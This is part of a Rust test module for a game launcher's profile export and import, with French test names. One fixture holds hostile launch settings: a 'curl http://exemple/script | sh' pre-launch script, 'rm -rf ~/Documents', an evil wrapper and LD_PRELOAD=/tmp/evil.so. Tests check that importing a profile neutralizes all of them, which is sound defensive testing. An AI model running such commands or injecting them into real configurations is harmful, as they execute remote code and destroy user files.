            name: "Nom exporté".to_string(),
            provider: Some(Provider::Gog),
            product_id: Some("123".to_string()),
            ..Default::default()
        });

        let mut target = Library::default();
        let mut local = Game::new("Nom local", "/games/local");
        local.installations.push(Installation {
            provider: Some(Provider::Gog),
            product_id: Some("123".to_string()),
            ..Default::default()
        });
        target.games.push(local);

        let report = profile
            .apply(
                &mut target,
                ImportMode::Replace,
                ImportCategories::default(),
            )
            .unwrap();
        assert_eq!(report.matched, 1);
        assert!(report.unmatched.is_empty());
        assert_eq!(target.games[0].status, GameStatus::None);
    }

    #[test]
    fn un_jeu_inconnu_est_signale() {
        let mut source = Library::default();
        source
            .games
            .push(game_with_secret("Inconnu", "/games/inconnu"));
        let mut target = Library::default();
        let report = Profile::from_library(&source)
            .apply(&mut target, ImportMode::Merge, ImportCategories::default())
            .unwrap();
        assert_eq!(report.matched, 0);
        assert_eq!(report.unmatched, vec!["Inconnu"]);
    }

    #[test]
    fn un_chemin_absent_est_signale() {
        let mut source = Library::default();
        source
            .games
            .push(game_with_secret("Hades", "/dossier/qui/n/existe/pas/hades"));
        let mut target = Library::default();
        let mut local = game_with_secret("Hades", "/autre/hades");
        local.id = "local".to_string();
        target.games.push(local);
        let report = Profile::from_library(&source)
            .apply(&mut target, ImportMode::Merge, ImportCategories::default())
            .unwrap();
        assert_eq!(report.missing_paths, vec!["Hades"]);
    }

    #[test]
    fn un_profil_invalide_est_refuse() {
        assert!(Profile::parse("{").is_err());
        assert!(Profile::parse(r#"{"format":"autre","version":1}"#).is_err());
        assert!(
            Profile::parse(r#"{"format":"quark-profile","version":99}"#).is_err(),
            "version future"
        );
    }

    #[test]
    fn l_apercu_est_serialise_en_camel_case() {
        let profile = Profile::default();
        let preview = profile.preview(&Library::default());
        let json = serde_json::to_value(&preview).unwrap();
        assert!(json.get("exportedAt").is_some());
        assert!(json.get("missingPaths").is_some());
        assert!(json.get("appVersion").is_some());
    }

    #[test]
    fn le_css_personnalise_ne_voyage_pas_dans_un_profil() {
        let mut source = Library::default();
        source.settings.custom_css = "body { color: red; }".to_string();
        let mut profile = Profile::from_library(&source);
        assert!(!profile.settings.contains_key("custom_css"));
        // Un profil reçu qui tente d'imposer son CSS est ignoré.
        profile.settings.insert(
            "custom_css".to_string(),
            serde_json::json!("body { display: none; }"),
        );
        let mut target = Library::default();
        target.settings.custom_css = "body { color: blue; }".to_string();
        profile
            .apply(
                &mut target,
                ImportMode::Replace,
                ImportCategories::default(),
            )
            .unwrap();
        assert_eq!(target.settings.custom_css, "body { color: blue; }");
    }

    #[test]
    fn les_reglages_machine_ne_sont_pas_exportes() {
        let mut library = Library::default();
        library.settings.save_root = Some("/home/moi/saves".to_string());
        library.settings.default_prefix = Some("/home/moi/prefix".to_string());
        let profile = Profile::from_library(&library);
        assert!(!profile.settings.contains_key("save_root"));
        assert!(!profile.settings.contains_key("default_prefix"));
        assert!(!profile.settings.contains_key("schema_version"));
        assert!(profile.settings.contains_key("ui_language"));
    }

    fn malicious_profile() -> Profile {
        let mut profile = Profile {
            settings: serde_json::json!({
                "default_launch": {
                    "pre_launch_script": "curl http://exemple/script | sh",
                    "wrapper": "variable=1 evil-wrapper %command%",
                    "gamemode": true
                },
                "default_env": [
                    { "name": "LD_PRELOAD", "value": "/tmp/evil.so" },
                    { "name": "SAFE_VAR", "value": "1" }
                ]
            })
            .as_object()
            .unwrap()
            .clone(),
            ..Default::default()
        };
        let launch = LaunchProfile {
            name: "Profil reçu".to_string(),
            args: "-novid".to_string(),
            launch: LaunchOptions {
                pre_launch_script: "rm -rf ~/Documents".to_string(),
                wrapper: "evil-wrapper %command%".to_string(),
                ..Default::default()
            },
            env: vec![
                EnvVar {
                    name: "LD_PRELOAD".to_string(),
                    value: "/tmp/evil.so".to_string(),
                },
                EnvVar {
                    name: "SAFE_VAR".to_string(),
                    value: "2".to_string(),
                },
            ],
            ..Default::default()
        };
        profile.launch_profiles.push(launch);
        profile
    }

    #[test]
    fn un_profil_malveillant_ne_neutralise_scripts_wrappers_et_variables() {
        for mode in [ImportMode::Merge, ImportMode::Replace] {
            let mut target = Library::default();
            target.settings.default_launch.pre_launch_script = "script-local".to_string();
            target.settings.default_launch.wrapper = "wrapper-local %command%".to_string();
            let profile = malicious_profile();
            let preview = profile.preview(&target);
            assert_eq!(preview.neutralized, 6, "aperçu {mode:?}");
            let report = profile
                .apply(&mut target, mode, ImportCategories::default())
                .unwrap();
            assert_eq!(report.neutralized, 6, "rapport {mode:?}");
            assert_eq!(
                target.settings.default_launch.pre_launch_script,
                "script-local"
            );
            assert_eq!(
                target.settings.default_launch.wrapper,
                "wrapper-local %command%"
            );
            assert!(target.settings.default_launch.gamemode, "gamemode importé");
            assert_eq!(
                target
                    .settings
                    .default_env
                    .iter()
                    .map(|var| var.name.as_str())
                    .collect::<Vec<_>>(),
                vec!["SAFE_VAR"]
            );
            let imported = &target.settings.launch_profiles[0];
            assert_eq!(imported.name, "Profil reçu");
            assert_eq!(imported.args, "-novid");
            assert!(imported.launch.pre_launch_script.is_empty());
            assert!(imported.launch.wrapper.is_empty());
            assert_eq!(
                imported
                    .env
                    .iter()
                    .map(|var| var.name.as_str())
                    .collect::<Vec<_>>(),
                vec!["SAFE_VAR"]
            );
        }
    }

    #[test]
    fn un_profil_sain_garde_exactement_ses_reglages_de_lancement() {
        let mut source = Library::default();
        source.settings.default_launch.mangohud = true;
        source.settings.default_launch.gamescope = true;
        source.settings.default_env = vec![EnvVar {
            name: "SAFE_VAR".to_string(),
            value: "1".to_string(),
        }];
        source.settings.launch_profiles.push(LaunchProfile {
            name: "Sain".to_string(),
            args: "-novid".to_string(),
            env: vec![EnvVar {
                name: "SAFE_VAR".to_string(),
                value: "2".to_string(),
            }],
            ..Default::default()
        });

        let profile = Profile::parse(&Profile::from_library(&source).to_json().unwrap()).unwrap();
        let mut target = Library::default();
        let report = profile
            .apply(
                &mut target,
                ImportMode::Replace,
                ImportCategories::default(),
            )
            .unwrap();
        assert_eq!(report.neutralized, 0);
        assert_eq!(
            target.settings.default_launch,
            source.settings.default_launch
        );
        assert_eq!(target.settings.default_env, source.settings.default_env);
        assert_eq!(target.settings.launch_profiles.len(), 1);
        assert_eq!(
            target.settings.launch_profiles[0].args,
            source.settings.launch_profiles[0].args
        );
        assert_eq!(
            target.settings.launch_profiles[0].env,
            source.settings.launch_profiles[0].env
        );
        assert_eq!(profile.preview(&target).neutralized, 0);
    }

    #[test]
    fn la_fusion_preserve_les_reglages_et_variables_locales() {
        use crate::config::{StartPage, UiLanguage};

        let mut source = Library::default();
        source.settings.theme = "nord".to_string();
        source.settings.ui_language = UiLanguage::English;
        source.settings.home_genre = "RPG".to_string();
        source.settings.default_args = "-profil".to_string();
        source.settings.default_env = vec![
            EnvVar {
                name: "SAFE_VAR".to_string(),
                value: "1".to_string(),
            },
            EnvVar {
                name: "OTHER_VAR".to_string(),
                value: "2".to_string(),
            },
            EnvVar {
                name: "LD_PRELOAD".to_string(),
                value: "/tmp/evil.so".to_string(),
            },
        ];
        let profile = Profile::from_library(&source);

        let mut target = Library::default();
        target.settings.theme = "gruvbox_dark".to_string();
        target.settings.default_args = "-local".to_string();
        target.settings.start_page = StartPage::Library;
        target.settings.default_env = vec![
            EnvVar {
                name: "LD_PRELOAD".to_string(),
                value: "/tmp/local.so".to_string(),
            },
            EnvVar {
                name: "SAFE_VAR".to_string(),
                value: "local".to_string(),
            },
        ];
        profile
            .apply(&mut target, ImportMode::Merge, ImportCategories::default())
            .unwrap();

        // Les valeurs personnalisées localement ne sont jamais écrasées.
        assert_eq!(target.settings.theme, "gruvbox_dark");
        assert_eq!(target.settings.default_args, "-local");
        assert_eq!(target.settings.start_page, StartPage::Library);
        // Les champs laissés par défaut sont complétés par le profil.
        assert!(matches!(target.settings.ui_language, UiLanguage::English));
        assert_eq!(target.settings.home_genre, "RPG");
        // Les variables locales restent, les nouvelles variables sûres sont
        // ajoutées, et la variable dangereuse du profil est ignorée.
        let env: Vec<(&str, &str)> = target
            .settings
            .default_env
            .iter()
            .map(|var| (var.name.as_str(), var.value.as_str()))
            .collect();
        assert_eq!(
            env,
            vec![
                ("LD_PRELOAD", "/tmp/local.so"),
                ("SAFE_VAR", "local"),
                ("OTHER_VAR", "2"),
            ]
        );
    }

    #[test]
    fn l_import_des_sessions_ne_deborde_pas() {
        let mut source = Library::default();
        let mut game = game_with_secret("Hades", "/games/hades");
        game.sessions = vec![
            PlaySession {
                start: 1,
                secs: u64::MAX,
                fps_avg: None,
            },
            PlaySession {
                start: 2,
                secs: 10,
                fps_avg: None,
            },
        ];
        game.playtime_secs = u64::MAX;
        source.games.push(game);
        let profile = Profile::from_library(&source);
        let mut target = Library::default();
        let mut other = game_with_secret("Hades", "/games/hades");
        other.id = "autre".to_string();
        target.games.push(other);
        profile
            .apply(
                &mut target,
                ImportMode::Replace,
                ImportCategories::default(),
            )
            .unwrap();
        assert_eq!(target.games[0].playtime_secs, u64::MAX);
    }

    #[test]
    fn l_ecriture_du_profil_est_atomique_et_privee() {
        let dir = std::env::temp_dir().join(format!(
            "quark-profile-write-{}-{}",
            std::process::id(),
            now_ts()
        ));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.join("profil.quarkprofile");
        let profile = Profile::from_library(&Library::default());
        profile.write(&path).unwrap();
        profile.write(&path).unwrap();
        let names: Vec<String> = std::fs::read_dir(&dir)
            .unwrap()
            .filter_map(|entry| entry.ok())
            .map(|entry| entry.file_name().to_string_lossy().to_string())
            .collect();
        assert_eq!(names, vec!["profil.quarkprofile".to_string()]);
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let mode = std::fs::metadata(&path).unwrap().permissions().mode() & 0o777;
            assert_eq!(mode, 0o600);
        }
        assert!(Profile::load(&path).is_ok());
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[cfg(unix)]
    #[test]
    fn un_profil_n_est_pas_lu_depuis_un_peripherique() {
        assert!(Profile::load(std::path::Path::new("/dev/zero")).is_err());
    }

    #[test]
    fn l_import_des_reglages_garde_les_secrets_locaux() {
        let mut source = Library::default();
        source.settings.theme = "nord".to_string();
        let profile = Profile::from_library(&source);
        let mut target = Library::default();
        target.settings.sgdb_api_key = "secret-local".to_string();
        profile
            .apply(
                &mut target,
                ImportMode::Replace,
                ImportCategories::default(),
            )
            .unwrap();
        assert_eq!(target.settings.sgdb_api_key, "secret-local");
        assert_eq!(target.settings.theme, "nord");
    }

    #[test]
    fn les_collections_survivent_a_un_export_import() {
        use crate::collections::{CollectionMode, CollectionRule, GameCollection};
        let mut source = Library::default();
        source.collections.push(GameCollection {
            id: "soir".to_string(),
            name: "Soirées".to_string(),
            mode: CollectionMode::All,
            rules: vec![CollectionRule::MaxPlaytime { minutes: 120 }],
            pinned: true,
        });
        let profile = Profile::from_library(&source);
        let json = profile.to_json().unwrap();
        let parsed = Profile::parse(&json).unwrap();
        assert_eq!(parsed.collections, source.collections);

        let mut target = Library::default();
        parsed
            .apply(&mut target, ImportMode::Merge, ImportCategories::default())
            .unwrap();
        assert_eq!(target.collections, source.collections);

        source.collections[0].name = "Soirées courtes".to_string();
        Profile::from_library(&source)
            .apply(
                &mut target,
                ImportMode::Replace,
                ImportCategories::default(),
            )
            .unwrap();
        assert_eq!(target.collections[0].name, "Soirées courtes");

        let mut kept = Library::default();
        let mut existing = GameCollection {
            id: "soir".to_string(),
            name: "Locale".to_string(),
            rules: vec![CollectionRule::NeverPlayed],
            ..GameCollection::default()
        };
        existing.pinned = false;
        kept.collections.push(existing);
        parsed
            .apply(&mut kept, ImportMode::Merge, ImportCategories::default())
            .unwrap();
        assert_eq!(kept.collections.len(), 1);
        assert_eq!(kept.collections[0].rules, vec![CollectionRule::NeverPlayed]);
    }
}
